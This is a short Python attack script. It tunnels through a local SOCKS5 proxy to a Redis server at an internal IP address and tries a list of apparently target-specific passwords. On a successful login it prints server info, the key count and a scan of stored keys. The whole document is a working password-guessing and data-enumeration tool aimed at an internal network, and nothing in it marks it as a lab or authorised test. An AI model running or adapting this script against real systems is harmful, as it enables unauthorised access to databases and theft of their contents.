import socket,struct,time
SOCKS=('127.0.0.1',10819)
def sc(host,port,t=6):
    s=socket.socket(); s.settimeout(t); s.connect(SOCKS)
    s.sendall(b'\x05\x01\x00'); s.recv(2)
    s.sendall(b'\x05\x01\x00\x01'+socket.inet_aton(host)+struct.pack('>H',port))
    s.recv(10); return s
def rd(s):
    s.settimeout(2); d=b''
    try:
        while True:
            b=s.recv(65536)
            if not b: break
            d+=b
            if len(b)<65536: break
    except Exception: pass
    return d
def rr(s,c):
    s.sendall(c.encode()+b'\r\n'); time.sleep(0.1); return rd(s)
cands=['postgres','mysql_he8x4P','rootsugar','826563886','pony2024','kesiv20261122','admin','1801pony','s%50419','sugar','redis','password','123456','kesiv','Pony.letter','pony','kesiv#2026']
host='10.89.11.3'; port=6379
for pw in cands:
    try:
        s=sc(host,port); r=rr(s,'AUTH '+pw)
        if r.startswith(b'+OK'):
            print('REDIS_OK pw=%r'%pw)
            print('INFO=',rr(s,'INFO server')[:260])
            print('DBSIZE=',rr(s,'DBSIZE'))
            print('SCAN=',rr(s,'SCAN 0 COUNT 100')[:900])
            s.close(); break
        else:
            s.close()
    except Exception as e:
        print('EXC',pw,e)
else:
    print('REDIS_NO_MATCH')
